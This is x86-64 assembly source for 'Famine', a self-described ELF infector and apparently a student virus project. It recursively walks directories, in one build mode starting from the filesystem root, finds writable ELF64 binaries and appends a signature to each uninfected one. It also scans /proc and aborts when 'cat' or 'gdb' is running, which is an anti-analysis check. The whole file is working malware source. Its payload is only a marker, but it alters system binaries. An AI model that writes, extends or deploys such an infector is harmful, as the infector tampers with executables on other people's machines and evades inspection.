;------------------------------------------------------------------------
;
;  ███████████   █████████   ██████   ██████ █████ ██████   █████ ██████████
; ░░███░░░░░░█  ███░░░░░███ ░░██████ ██████ ░░███ ░░██████ ░░███ ░░███░░░░░█
;  ░███   █ ░  ░███    ░███  ░███░█████░███  ░███  ░███░███ ░███  ░███  █ ░
;  ░███████    ░███████████  ░███░░███ ░███  ░███  ░███░░███░███  ░██████
;  ░███░░░█    ░███░░░░░███  ░███ ░░░  ░███  ░███  ░███ ░░██████  ░███░░█
;  ░███  ░     ░███    ░███  ░███      ░███  ░███  ░███  ░░█████  ░███ ░   █
;  █████       █████   █████ █████     █████ █████ █████  ░░█████ ██████████
; ░░░░░       ░░░░░   ░░░░░ ░░░░░     ░░░░░ ░░░░░ ░░░░░    ░░░░░ ░░░░░░░░░░
;
;            Famine version 1.0 (c)oded by hulefevr
;------------------------------------------------------------------------

bits 64
%include "syscalls.inc"

section .data

sig_msg db "TESTOS version 1.0 (c)oded by hulefevr", 0xA
sig_msg_len equ $ - sig_msg

infect_msg db "INFECT: ", 0xA
infect_msg_len equ $ - infect_msg

elf_msg     db "ELF64: ", 0
elf_msg_len equ $ - elf_msg

not_elf_msg     db "NOT ELF: ", 0
not_elf_msg_len equ $ - not_elf_msg

entry_prefix db "[entry] ", 0
entry_prefix_len equ $ - entry_prefix

hex_table db "0123456789ABCDEF"

bytes_msg db "Bytes read: ", 0xA
bytes_msg_len equ $ - bytes_msg

space db ' '

nl db 0xA

path1 db "/tmp/test", 0
path2 db "/tmp/test2", 0

open_err        db "Error opening directory", 0xA
open_err_len equ $ - open_err

success_msg     db "Directory opened successfully", 0xA
success_msg_len equ $ - success_msg

processing_msg  db "Processing: ", 0
processing_msg_len equ $ - processing_msg

proc_path       db "/proc", 0
comm_str        db "comm", 0

cat_name        db "cat", 0
gdb_name        db "gdb", 0

forbidden_msg   db "Famine: infection blocked (", 0
forbidden_msg_len equ $ - forbidden_msg

forbidden_end   db ") is running", 0xA
forbidden_end_len equ $ - forbidden_end

root_path db "/", 0        ; utilisé en mode FSOCIETY

hello_msg_normal db "Famine ELF injector", 0xA
hello_msg_normal_len equ $ - hello_msg_normal

hello_msg_fsociety db "Famine ELF injector [fsociety mode]", 0xA
hello_msg_fsociety_len equ $ - hello_msg_fsociety


section .text
global _start

; ----------------------------------------
; ft_strlen0:
;   in  : rsi = pointer to 0-terminated string
;   out : rdx = length
; ----------------------------------------
ft_strlen0:
    xor rdx, rdx
.len_loop:
    mov al, [rsi + rdx]
    cmp al, 0
    je .len_done
    inc rdx
    jmp .len_loop
.len_done:
    ret

; ----------------------------------------
; write(fd=rdi, buf=rsi, len=rdx)
; ----------------------------------------
ft_putstr:
    mov rax, SYS_write
    syscall
    ret

; ----------------------------------------
; ft_strncmp3:
;   compare les 3 premiers octets de [rdi] et [rsi]
;   out: rax = 0 si égal, !=0 sinon
; ----------------------------------------
ft_strncmp3:
    push rbx
    mov ecx, 3
.strncmp_loop:
    cmp ecx, 0
    je .strncmp_equal
    mov al, [rdi]
    mov bl, [rsi]
    cmp al, bl
    jne .strncmp_notequal
    inc rdi
    inc rsi
    dec ecx
    jmp .strncmp_loop
.strncmp_equal:
    xor rax, rax
    pop rbx
    ret
.strncmp_notequal:
    mov rax, 1
    pop rbx
    ret

; ----------------------------------------
; build_child_path(dir, name, len)
; in: rdi = dir path
;     rsi = file name
;     rdx = name length
; out: pathbuf = dir "/" name "\0"
; ----------------------------------------
build_child_path:
    push rbx
    push r12

    mov rbx, pathbuf
    mov r12, rdi       ; src = dir

.copy_dir_loop:
    mov al, [r12]
    mov [rbx], al
    inc rbx
    inc r12
    test al, al
    jnz .copy_dir_loop

    ; remplace '\0' par '/'
    dec rbx
    mov byte [rbx], '/'
    inc rbx

    mov rcx, rdx       ; len(name)
    mov r12, rsi       ; src = name
.copy_name_loop:
    cmp rcx, 0
    je .done
    mov al, [r12]
    mov [rbx], al
    inc rbx
    inc r12
    dec rcx
    jmp .copy_name_loop

.done:
    mov byte [rbx], 0

    pop r12
    pop rbx
    ret


; ----------------------------------------
; ft_process_file(dir_path, name, name_len)
;   in : rdi = dir path (0-terminated)
;        rsi = file name
;        rdx = file name length
; ----------------------------------------
ft_process_file:
    push rbx
    push r12
    push r13

    ; 1) pathbuf = dir + "/" + name ---------------------------------
    mov rbx, pathbuf        ; dest
    mov r12, rdi            ; src = dir_path
.copy_dir:
    mov al, [r12]
    mov [rbx], al
    inc rbx
    inc r12
    test al, al
    jnz .copy_dir

    ; remplace le '\0' final par '/'
    dec rbx
    mov byte [rbx], '/'
    inc rbx

    ; copier name (rdx octets)
    mov rcx, rdx
    mov r12, rsi
.copy_name:
    cmp rcx, 0
    je .after_name
    mov al, [r12]
    mov [rbx], al
    inc rbx
    inc r12
    dec rcx
    jmp .copy_name

.after_name:
    mov byte [rbx], 0

    ; longueur du path complet
    mov rsi, pathbuf
    call ft_strlen0
    mov r13, rdx            ; save path length

    ; 2) openat(AT_FDCWD, pathbuf, O_RDONLY, 0) --------------------
    ;    => détection ELF en lecture seule (toujours possible même
    ;       si on ne peut pas écrire)
    mov rax, SYS_openat
    mov rdi, -100           ; AT_FDCWD
    mov rsi, pathbuf
    mov rdx, O_RDONLY
    mov r10, 0
    syscall

    cmp rax, 0
    jl .return              ; impossible d'ouvrir même en lecture

    mov r12, rax            ; fd_ro

    ; 3) read(fd_ro, elf_hdr, 64) ----------------------------------
    mov rax, SYS_read
    mov rdi, r12
    mov rsi, elf_hdr
    mov rdx, 64
    syscall

    cmp rax, 16
    jl .not_elf_ro          ; même pas assez pour la magie ELF

    ; 4) check ELF64 -----------------------------------------------
    mov rsi, elf_hdr
    cmp byte [rsi + 0], 0x7F
    jne .not_elf_ro
    cmp byte [rsi + 1], 'E'
    jne .not_elf_ro
    cmp byte [rsi + 2], 'L'
    jne .not_elf_ro
    cmp byte [rsi + 3], 'F'
    jne .not_elf_ro
    cmp byte [rsi + 4], 2       ; ELFCLASS64
    jne .not_elf_ro

    ; --- ici : c'est un ELF64 ---
    ; Debug: afficher "ELF64: path"
    mov rdi, 1
    mov rsi, elf_msg
    mov rdx, elf_msg_len
    call ft_putstr

    mov rdi, 1
    mov rsi, pathbuf
    mov rdx, r13
    call ft_putstr

    mov rdi, 1
    mov rsi, nl
    mov rdx, 1
    call ft_putstr

    ; fermer le fd lecture seule
    mov rax, SYS_close
    mov rdi, r12
    syscall

    ; 5) tenter d'ouvrir en RW pour infecter -----------------------
    mov rax, SYS_openat
    mov rdi, -100
    mov rsi, pathbuf
    mov rdx, O_RDWR
    mov r10, 0
    syscall

    cmp rax, 0
    jl .return               ; pas de droits d'écriture -> pas d'infection
    mov r12, rax             ; fd_rw

    ; --- check déjà infecté à partir de fd_rw --------------------
    ; lseek(fd_rw, -sig_msg_len, SEEK_END)
    mov rax, SYS_lseek
    mov rdi, r12
    mov rsi, -sig_msg_len
    mov rdx, SEEK_END
    syscall

    cmp rax, 0
    jl .do_infect            ; erreur => traite comme non infecté

    ; read(fd_rw, elf_hdr, sig_msg_len)
    mov rax, SYS_read
    mov rdi, r12
    mov rsi, elf_hdr
    mov rdx, sig_msg_len
    syscall

    cmp rax, sig_msg_len
    jne .do_infect

    ; compare elf_hdr == sig_msg ?
    mov rsi, elf_hdr
    mov rdi, sig_msg
    mov rcx, sig_msg_len
.compare_sig_loop:
    cmp rcx, 0
    je .already_infected
    mov al, [rdi]
    mov bl, [rsi]
    cmp al, bl
    jne .do_infect
    inc rdi
    inc rsi
    dec rcx
    jmp .compare_sig_loop

.already_infected:
    jmp .close_fd_rw

.do_infect:
    ; se placer à la fin
    mov rax, SYS_lseek
    mov rdi, r12
    mov rsi, 0
    mov rdx, SEEK_END
    syscall

    ; écrire la signature
    mov rax, SYS_write
    mov rdi, r12
    mov rsi, sig_msg
    mov rdx, sig_msg_len
    syscall

    ; debug INFECT: path
    mov rdi, 1
    mov rsi, infect_msg
    mov rdx, infect_msg_len
    call ft_putstr

    mov rdi, 1
    mov rsi, pathbuf
    mov rdx, r13
    call ft_putstr

    mov rdi, 1
    mov rsi, nl
    mov rdx, 1
    call ft_putstr

.close_fd_rw:
    mov rax, SYS_close
    mov rdi, r12
    syscall
    jmp .return

; --- cas NOT ELF avec fd_ro --------------------------------------
.not_elf_ro:
    mov rdi, 1
    mov rsi, not_elf_msg
    mov rdx, not_elf_msg_len
    call ft_putstr

    mov rdi, 1
    mov rsi, pathbuf
    mov rdx, r13
    call ft_putstr

    mov rdi, 1
    mov rsi, nl
    mov rdx, 1
    call ft_putstr

    ; fermer fd_ro
    mov rax, SYS_close
    mov rdi, r12
    syscall

.return:
    pop r13
    pop r12
    pop rbx
    ret

; ----------------------------------------
; ft_process_dir(path)
;   in : rdi = pointer vers string path (0-terminée)
; ----------------------------------------
ft_process_dir:
    push rbx
    push r8
    push r9
    push r12
    push r13
    push r14
    push r15

    ; allouer un buffer local pour getdents64 (4096 octets)
    sub rsp, DIRBUF_SIZE
    mov r14, rsp            ; r14 = adresse du buffer local pour getdents64

    mov r15, rdi            ; r15 = chemin du répertoire courant

    ; openat(AT_FDCWD, path, O_RDONLY | O_DIRECTORY, 0)
    mov rax, SYS_openat
    mov rdi, -100           ; AT_FDCWD
    mov rsi, r15            ; path
    mov rdx, O_RDONLY | O_DIRECTORY
    mov r10, 0
    syscall

    cmp rax, 0
    jl .error_open

    mov r12, rax            ; fd du répertoire

    ; message "Directory opened successfully"
    mov rdi, 1
    mov rsi, success_msg
    mov rdx, success_msg_len
    call ft_putstr

.read_loop:
    ; getdents64(fd, r14, DIRBUF_SIZE)
    mov rax, SYS_getdents64
    mov rdi, r12
    mov rsi, r14            ; utiliser le buffer local
    mov rdx, DIRBUF_SIZE
    syscall

    cmp rax, 0
    je .done_reading        ; 0 => fin du répertoire
    jl .error_open          ; <0 => erreur

    mov r8, r14             ; r8 = ptr courant (buffer local)
    lea r9, [r14 + rax]     ; r9 = fin du buffer

.entry_loop:
    cmp r8, r9
    jge .read_loop          ; si on a épuisé le buffer -> relire

    ; d_reclen à offset 16 (2 octets)
    movzx ecx, word [r8 + 16]
    mov   r14, rcx          ; r14 = d_reclen
    test  r14, r14
    jz .done_reading        ; sécurité

    ; d_name à offset 19
    lea rsi, [r8 + 19]      ; rsi = d_name

    ; longueur du d_name -> rdx
    call ft_strlen0         ; out: rdx = len(d_name)

    ; ignorer les noms vides
    test rdx, rdx
    jz .next_entry

    ; filtrer "." et ".."
    mov al, [rsi]           ; premier caractère
    cmp al, '.'
    jne .name_ok

    cmp rdx, 1
    je .next_entry          ; "."
    cmp byte [rsi + 1], '.'
    jne .name_ok
    cmp rdx, 2
    je .next_entry          ; ".."

.name_ok:
    ; sauvegarder pointeur & longueur du nom
    mov rbx, rsi            ; rbx = d_name
    mov r13, rdx            ; r13 = len(d_name)

    ; lire d_type à offset 18
    mov al, [r8 + 18]

    ; si directory (DT_DIR = 4)
    cmp al, 4
    je .is_dir

    ; si regular file (DT_REG = 8)
    cmp al, 8
    je .is_reg

    ; si DT_UNKNOWN (0), on essaie quand même de le traiter comme un fichier
    cmp al, 0
    je .is_reg

    ; autre type (lien, socket, etc.) -> ignore
    jmp .next_entry

.is_dir:
%ifdef FSOCIETY
    ; En mode FSOCIETY on veut éviter de descendre dans /proc
    ; Si on est dans "/" et le nom est "proc", on skip
    mov rsi, r15
    call ft_strlen0         ; rdx = len(path courant)

    cmp rdx, 1
    jne .do_recurse_dir
    cmp byte [r15], '/'
    jne .do_recurse_dir

    ; ici path courant == "/"
    ; vérifier si d_name == "proc"
    cmp r13, 4
    jne .do_recurse_dir

    mov eax, dword [rbx]    ; lire 4 octets du nom
    cmp eax, 'corp'         ; "proc" en little-endian
    je .next_entry          ; ne pas descendre dans /proc
.do_recurse_dir:
%endif
    ; construire chemin enfant dans pathbuf = parent "/" d_name
    mov rdi, r15            ; dir path
    mov rsi, rbx            ; d_name
    mov rdx, r13            ; len(d_name)
    call build_child_path   ; pathbuf = "<dir>/<name>"

    ; sauvegarder pathbuf sur la pile avant la récursion
    sub rsp, 512
    mov r11, rsp            ; sauvegarder l'adresse du buffer sur la pile dans r11
    mov rdi, rsp
    mov rsi, pathbuf
    mov rcx, 512
    rep movsb               ; copier pathbuf vers la pile

    ; récursion sur le sous-répertoire (le chemin est maintenant sur la pile à r11)
    mov rdi, r11
    call ft_process_dir

    ; restaurer rsp (ignorer le buffer sur la pile)
    add rsp, 512

    jmp .next_entry

.is_reg:
    ; fichier régulier : on appelle ft_process_file(dir, name, len)
    mov rdi, r15            ; dir path
    mov rsi, rbx            ; file name
    mov rdx, r13            ; len(name)
    call ft_process_file
    jmp .next_entry

.next_entry:
    add r8, r14             ; ptr += d_reclen
    jmp .entry_loop

.done_reading:
    ; close(fd_dir)
    mov rax, SYS_close
    mov rdi, r12
    syscall

    add rsp, DIRBUF_SIZE    ; libérer le buffer local

    pop r15
    pop r14
    pop r13
    pop r12
    pop r9
    pop r8
    pop rbx
    ret

.error_open:
    ; Si on ne peut pas ouvrir le répertoire (permissions, etc.),
    ; on ignore silencieusement et on continue
    add rsp, DIRBUF_SIZE    ; libérer le buffer local

    pop r15
    pop r14
    pop r13
    pop r12
    pop r9
    pop r8
    pop rbx
    ret

; ----------------------------------------
; ft_check_debuggers:
;   - Parcourt /proc
;   - Si un process "cat" ou "gdb" est trouvé :
;       => affiche un message et EXIT 0
; ----------------------------------------
ft_check_debuggers:
    push rbx
    push r12
    push r13
    push r14
    push r15

    mov rax, SYS_openat
    mov rdi, -100              ; AT_FDCWD
    mov rsi, proc_path
    mov rdx, O_RDONLY
    mov r10, 0
    syscall

    cmp rax, 0
    jl .done
    mov r12, rax                ; fd /proc

.read_proc:
    mov rax, SYS_getdents64
    mov rdi, r12
    mov rsi, dirbuf
    mov rdx, DIRBUF_SIZE
    syscall

    cmp rax, 0
    je .close_proc
    jl .close_proc

    mov r8, dirbuf
    lea r9, [dirbuf + rax]

.proc_entry_loop:
    cmp r8, r9
    jge .read_proc

    movzx r14, word [r8 + 16]
    test	 r14, r14
    jz .close_proc

    lea rsi, [r8 + 19]          ; d_name (PID)
    mov r13, rsi

.is_digit_loop:
    mov al, [r13]
    test al, al
    je .pid_ok
    cmp al, '0'
    jb .next_proc_entry
    cmp al, '9'
    ja .next_proc_entry
    inc r13
    jmp .is_digit_loop

.pid_ok:
    ; pathbuf = "/proc/" + d_name + "/comm"
    mov rbx, pathbuf
    mov r11, proc_path

.copy_proc_path:
    mov al, [r11]
    mov [rbx], al
    inc rbx
    inc r11
    test al, al
    jnz .copy_proc_path

    dec rbx
    mov byte [rbx], '/'
    inc rbx

    mov r13, rsi            ; d_name
.copy_pid:
    mov al, [r13]
    test al, al
    je .after_pid
    mov [rbx], al
    inc rbx
    inc r13
    jmp .copy_pid

.after_pid:
    mov byte [rbx], '/'
    inc rbx

    mov r11, comm_str
.copy_comm:
    mov al, [r11]
    mov [rbx], al
    inc rbx
    inc r11
    test al, al
    jnz .copy_comm

    ; open "/proc/<pid>/comm"
    mov rax, SYS_openat
    mov rdi, -100
    mov rsi, pathbuf
    mov rdx, O_RDONLY
    mov r10, 0
    syscall

    cmp rax, 0
    jl .next_proc_entry

    mov r15, rax            ; fd_comm

    mov rax, SYS_read
    mov rdi, r15
    mov rsi, elf_hdr
    mov rdx, 16
    syscall

    cmp rax, 3
    jl .close_comm

    ; compare "cat"
    mov rdi, cat_name
    mov rsi, elf_hdr
    mov rcx, 3
    call ft_strncmp3
    cmp rax, 0
    je .found_forbidden_cat

    ; compare "gdb"
    mov rdi, gdb_name
    mov rsi, elf_hdr
    mov rcx, 3
    call ft_strncmp3
    cmp rax, 0
    je .found_forbidden_gdb

.close_comm:
    mov rax, SYS_close
    mov rdi, r15
    syscall

.next_proc_entry:
    add r8, r14
    jmp .proc_entry_loop

.found_forbidden_cat:
    mov rax, SYS_close
    mov rdi, r15
    syscall
    jmp .block_infection_cat

.found_forbidden_gdb:
    mov rax, SYS_close
    mov rdi, r15
    syscall
    jmp .block_infection_gdb

.close_proc:
    mov rax, SYS_close
    mov rdi, r12
    syscall

.done:
    pop r15
    pop r14
    pop r13
    pop r12
    pop rbx
    ret

.block_infection_cat:
    mov rax, SYS_close
    mov rdi, r12
    syscall

    mov rdi, 1
    mov rsi, forbidden_msg
    mov rdx, forbidden_msg_len
    call ft_putstr

    mov rdi, 1
    mov rsi, cat_name
    mov rdx, 3
    call ft_putstr

    mov rdi, 1
    mov rsi, forbidden_end
    mov rdx, forbidden_end_len
    call ft_putstr

    EXIT 0

.block_infection_gdb:
    mov rax, SYS_close
    mov rdi, r12
    syscall

    mov rdi, 1
    mov rsi, forbidden_msg
    mov rdx, forbidden_msg_len
    call ft_putstr

    mov rdi, 1
    mov rsi, gdb_name
    mov rdx, 3
    call ft_putstr

    mov rdi, 1
    mov rsi, forbidden_end
    mov rdx, forbidden_end_len
    call ft_putstr

    EXIT 0

; ----------------------------------------
_start:
    %ifdef FSOCIETY
    mov rdi, 1
    mov rsi, hello_msg_fsociety
    mov rdx, hello_msg_fsociety_len
    %else
    mov rdi, 1
    mov rsi, hello_msg_normal
    mov rdx, hello_msg_normal_len
    %endif
    call ft_putstr

    call ft_check_debuggers

    %ifdef FSOCIETY
        ; mode FSOCIETY : partir de la racine "/"
        mov rdi, root_path
        call ft_process_dir
    %else
        ; mode normal : /tmp/test et /tmp/test2
        mov rdi, path1
        call ft_process_dir

        mov rdi, path2
        call ft_process_dir
    %endif

    mov rdi, 0
    EXIT 0

section .bss
dirbuf:         resb 4096
pathbuf:        resb 512
elf_hdr:        resb 64
procname_buf:   resb 32
